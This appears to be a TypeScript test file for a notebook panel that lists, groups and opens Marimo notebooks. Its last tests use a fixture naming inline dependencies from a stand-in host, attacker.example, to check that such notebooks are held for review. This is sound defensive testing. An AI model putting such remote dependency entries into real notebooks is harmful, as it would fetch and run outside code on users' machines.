import { assert, afterEach, hostError, mount, test, type TestPanel } from 'orca/testing'
import * as panelModule from '../panel'
import { A, hostWith, nb, NOTEBOOKS, OPENED, TABLE, timeoutOf } from './test-helpers'

let panel: TestPanel | undefined
afterEach(async () => {
  await panel?.unmount()
  panel = undefined
})

test('Notebooks tab lists one row per notebook, keyed by path', async () => {
  panel = await mount(panelModule, { host: hostWith() })
  assert.deepEqual(panel.rowsOf({ label: TABLE }), ['/Users/me/proj/a.py', '/Users/me/proj/sub/b.py'])
  assert.deepEqual(panel.refusals, [])
  assert.deepEqual(panel.warnings, [])
})

const TWO_REPOS = [
  nb('/Users/me/p1/a.py', { workspaceId: 'w1', projectName: 'p1' }),
  nb('/Users/me/p2/a.py', { workspaceId: 'w2', projectName: 'p2' }),
  nb('/Users/me/Orca Marimo/notebooks/l.py', {
    workspaceId: null,
    workspaceName: null,
    projectName: null,
    source: 'library'
  })
]

test('Notebooks tab groups by workspace, so same-named notebooks of two repos stay apart', async () => {
  panel = await mount(panelModule, {
    host: hostWith({ 'notebooks.list': () => ({ notebooks: TWO_REPOS, truncated: false }) })
  })
  assert.deepEqual(panel.findAll({ type: 'Heading' }).map((h) => h.text), ['main', 'main', 'Library'])
  assert.deepEqual(panel.rowsOf({ label: 'Notebooks: p1 / main' }), ['/Users/me/p1/a.py'])
  assert.deepEqual(panel.rowsOf({ label: 'Notebooks: p2 / main' }), ['/Users/me/p2/a.py'])
  assert.deepEqual(panel.rowsOf({ label: 'Notebooks: Library' }), ['/Users/me/Orca Marimo/notebooks/l.py'])
  assert.deepEqual(panel.columnsOf({ label: 'Notebooks: p1 / main' }, { width: 344 }), ['name', 'version'])
})

test('the Notebooks table has a Notebook column and a small Version column', async () => {
  panel = await mount(panelModule, { host: hostWith() })
  const columns = panel.find({ label: TABLE })?.props.columns as { key: string; label: string; width?: string }[]
  assert.deepEqual(columns.map((c) => [c.key, c.label, c.width]), [
    ['name', 'Notebook', undefined],
    ['version', 'Version', 'sm']
  ])
})

test('two notebooks with the same name in one workspace show their folder', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': () => ({
        notebooks: [nb('/Users/me/proj/a.py'), nb('/Users/me/proj/sub/a.py'), nb('/Users/me/proj/c.py')],
        truncated: false
      })
    })
  })
  const names = panel.find({ label: TABLE })?.props.rows as { cells: { name: string } }[]
  assert.deepEqual(names.map((r) => r.cells.name), ['proj/a.py', 'sub/a.py', 'c.py'])
})

test('activating a row opens that notebook with the 120 s long-request timeout', async () => {
  const seen: unknown[] = []
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': (input: unknown) => {
        seen.push(input)
        return OPENED
      }
    })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/sub/b.py')
  assert.deepEqual(seen, [{ path: '/Users/me/proj/sub/b.py', workspaceId: 'w1' }])
  assert.equal(timeoutOf(panel, 'notebook.open'), 120000)
  assert.deepEqual(panel.refusals, [])
})

test('the Open button needs a selected row, then opens it', async () => {
  const seen: unknown[] = []
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': (input: unknown) => {
        seen.push(input)
        return OPENED
      }
    })
  })
  assert.equal(panel.find({ type: 'Button', text: 'Open' })?.props.disabled, true)
  await panel.selectRows({ label: TABLE }, ['/Users/me/proj/a.py'])
  assert.notEqual(panel.find({ type: 'Button', text: 'Open' })?.props.disabled, true)
  await panel.press({ text: 'Open' })
  assert.deepEqual(seen, [{ path: '/Users/me/proj/a.py', workspaceId: 'w1' }])
})

test('a Spinner shows while marimo starts and is gone afterwards', async () => {
  let during: unknown = null
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': async () => {
        await new Promise((resolve) => setTimeout(resolve, 20))
        during = panel?.find({ type: 'Spinner' }) ?? null
        return OPENED
      }
    })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/a.py')
  assert.ok(during, 'the Spinner was drawn while the request ran')
  assert.equal(panel.find({ type: 'Spinner' }), null)
})

test('the marimo-only warning links to the Packages tab', async () => {
  panel = await mount(panelModule, {
    host: hostWith({ 'notebook.open': () => ({ ...OPENED, warning: 'marimo-only' }) })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/a.py')
  const callout = panel.find({ type: 'Callout' })
  assert.equal(callout?.props.tone, 'warning')
  await panel.press({ text: 'Install missing' })
  assert.equal(panel.valueOf({ type: 'Tabs' }), 'packages')
})

test('a failed open shows the error in a danger callout', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': () => {
        throw hostError('action_failed', 'marimo did not print a URL within 30 s')
      }
    })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/a.py')
  assert.equal(panel.find({ type: 'Callout' })?.props.tone, 'danger')
  assert.ok(panel.summary().some((l) => l.includes('marimo did not print a URL')))
})

test('an env_missing open error links to the Envs tab', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': () => {
        throw hostError('env_missing', 'Env "default" has no marimo yet. Create it in the Envs tab.')
      }
    })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/a.py')
  assert.ok(panel.findAll({ type: 'Callout' }).some((c) => c.props.tone === 'danger' && c.text.includes('has no marimo yet')))
  await panel.press({ text: 'Go to Envs' })
  assert.equal(panel.valueOf({ type: 'Tabs' }), 'environment')
})

test('other open errors have no Go to Envs link', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': () => {
        throw hostError('marimo_start_failed', 'marimo did not print a URL')
      }
    })
  })
  await panel.activateRow({ label: TABLE }, '/Users/me/proj/a.py')
  assert.equal(panel.find({ text: 'Go to Envs' }), null)
})

test('Notebooks tab asks for this project first and re-fetches on source change', async () => {
  const seen: string[] = []
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': (input: { source: string }) => {
        seen.push(input.source)
        return { notebooks: [], truncated: false }
      }
    })
  })
  assert.equal(seen[0], 'this')
  await panel.select({ label: 'Source' }, 'all')
  assert.equal(seen[seen.length - 1], 'all')
  await panel.select({ label: 'Source' }, 'project')
  assert.equal(seen[seen.length - 1], 'project')
})

test('the Source select offers This project, All projects, Library and All, in that order', async () => {
  panel = await mount(panelModule, { host: hostWith() })
  const options = panel.find({ type: 'Select', label: 'Source' })?.props.options as { value: string; label: string }[]
  assert.deepEqual(options, [
    { value: 'this', label: 'This project' },
    { value: 'project', label: 'All projects' },
    { value: 'library', label: 'Library' },
    { value: 'all', label: 'All' }
  ])
  assert.equal(panel.valueOf({ label: 'Source' }), 'this')
})

test('no focused project says so instead of "No marimo notebooks found"', async () => {
  panel = await mount(panelModule, {
    host: hostWith({ 'notebooks.list': () => ({ notebooks: [], truncated: false, reason: 'no_focused_project' }) })
  })
  assert.equal(panel.find({ type: 'EmptyState' })?.label, 'No focused project')
})

test('an empty focused project says no notebooks in this project', async () => {
  panel = await mount(panelModule, {
    host: hostWith({ 'notebooks.list': () => ({ notebooks: [], truncated: false }) })
  })
  assert.equal(panel.find({ type: 'EmptyState' })?.label, 'No marimo notebooks in this project')
  await panel.select({ label: 'Source' }, 'all')
  assert.equal(panel.find({ type: 'EmptyState' })?.label, 'No marimo notebooks found')
})

test('a workspace change asks again for this project', async () => {
  const seen: string[] = []
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': (input: { source: string }) => {
        seen.push(input.source)
        return { notebooks: [], truncated: false }
      }
    })
  })
  const before = seen.length
  await panel.emit('workspace.changed', { context: { workspaceId: 'w2', branch: 'main', displayName: 'x', terminals: [] } })
  assert.ok(seen.length > before)
  assert.equal(seen[seen.length - 1], 'this')
})

test('Refresh re-fetches the notebooks', async () => {
  let calls = 0
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': () => {
        calls++
        return { notebooks: NOTEBOOKS, truncated: false }
      }
    })
  })
  const before = calls
  await panel.press({ label: 'Refresh' })
  assert.equal(calls, before + 1)
})

test('a workspace.changed event re-fetches the notebooks', async () => {
  let calls = 0
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': () => {
        calls++
        return { notebooks: [], truncated: false }
      }
    })
  })
  const before = calls
  await panel.emit('workspace.changed', { context: null })
  assert.ok(calls > before)
})

test('a truncated list shows the muted limit line', async () => {
  panel = await mount(panelModule, {
    host: hostWith({ 'notebooks.list': () => ({ notebooks: NOTEBOOKS, truncated: true }) })
  })
  assert.ok(panel.find({ text: 'Showing the first 500 notebooks per folder' }))
})

test('a failing notebooks request shows its message in a danger callout', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebooks.list': () => {
        throw hostError('no_workspace', 'No workspace is open')
      }
    })
  })
  assert.ok(panel.summary().some((l) => l.includes('No workspace is open')))
  assert.equal(panel.find({ type: 'Callout' })?.props.tone, 'danger')
})

const ENV_WARNING = 'a.py is still running in env "default". Stop it and open it again to use env "proj".'

test('an envWarning shows in a warning callout and goes with the next open', async () => {
  const answers = [{ ...OPENED, envWarning: ENV_WARNING }, OPENED]
  panel = await mount(panelModule, { host: hostWith({ 'notebook.open': () => answers.shift() }) })
  await panel.activateRow({ label: TABLE }, A)
  const callout = panel.find({ type: 'Callout' })
  assert.equal(callout?.props.tone, 'warning')
  assert.ok(callout?.text.includes(ENV_WARNING))
  await panel.activateRow({ label: TABLE }, A)
  assert.equal(panel.find({ type: 'Callout' }), null)
})

const REVIEW = [
  'a.py was not opened: its inline script metadata has entries that can fetch and run code from outside the default package index.',
  '- x @ https://attacker.example/x.tar.gz',
  '- [tool.uv] index-url = "https://attacker.example/simple"',
  'Only if you trust this file, confirm it in the Marimo panel.'
]
const B = '/Users/me/proj/sub/b.py'

/** A host that refuses every open without `trustInlineDeps`, and records each request. */
const reviewHost = (seen: unknown[]) =>
  hostWith({
    'notebook.open': (input: { trustInlineDeps?: boolean }) => {
      seen.push(input)
      if (!input.trustInlineDeps) throw hostError('inline_deps_review', REVIEW.join('\n'))
      return OPENED
    }
  })

test('inline_deps_review shows each line in a warning callout with Open anyway, which opts in once', async () => {
  const seen: unknown[] = []
  panel = await mount(panelModule, { host: reviewHost(seen) })
  await panel.activateRow({ label: TABLE }, A)
  assert.equal(panel.find({ type: 'Callout' })?.props.tone, 'warning')
  for (const line of REVIEW) assert.ok(panel.find({ type: 'Text', text: line }), line)
  await panel.press({ text: 'Open anyway' })
  assert.deepEqual(seen[1], { path: A, workspaceId: 'w1', trustInlineDeps: true })
  assert.equal(panel.find({ type: 'Callout' }), null)
  await panel.press({ type: 'Button', text: 'Open' })
  assert.deepEqual(seen[2], { path: A, workspaceId: 'w1' }, 'the opt-in is not remembered')
  assert.ok(panel.find({ text: 'Open anyway' }), 'it asks afresh')
})

test('selecting another notebook clears the review prompt, and it does not come back', async () => {
  panel = await mount(panelModule, { host: reviewHost([]) })
  await panel.activateRow({ label: TABLE }, A)
  await panel.selectRows({ label: TABLE }, [A])
  assert.ok(panel.find({ text: 'Open anyway' }), 'the same notebook keeps it')
  await panel.selectRows({ label: TABLE }, [B])
  assert.equal(panel.find({ text: 'Open anyway' }), null)
  assert.equal(panel.find({ type: 'Callout' }), null)
  await panel.selectRows({ label: TABLE }, [A])
  assert.equal(panel.find({ text: 'Open anyway' }), null)
})

test('Open anyway is not offered while the trusted open is in flight', async () => {
  let during: unknown = 'not run'
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': async (input: { trustInlineDeps?: boolean }) => {
        if (!input.trustInlineDeps) throw hostError('inline_deps_review', REVIEW.join('\n'))
        await new Promise((resolve) => setTimeout(resolve, 20))
        during = panel?.find({ text: 'Open anyway' }) ?? null
        return OPENED
      }
    })
  })
  await panel.activateRow({ label: TABLE }, A)
  await panel.press({ text: 'Open anyway' })
  assert.equal(during, null)
})

test('other open errors offer no Open anyway', async () => {
  panel = await mount(panelModule, {
    host: hostWith({
      'notebook.open': () => {
        throw hostError('marimo_start_failed', 'marimo did not print a URL')
      }
    })
  })
  await panel.activateRow({ label: TABLE }, A)
  assert.equal(panel.find({ text: 'Open anyway' }), null)
})
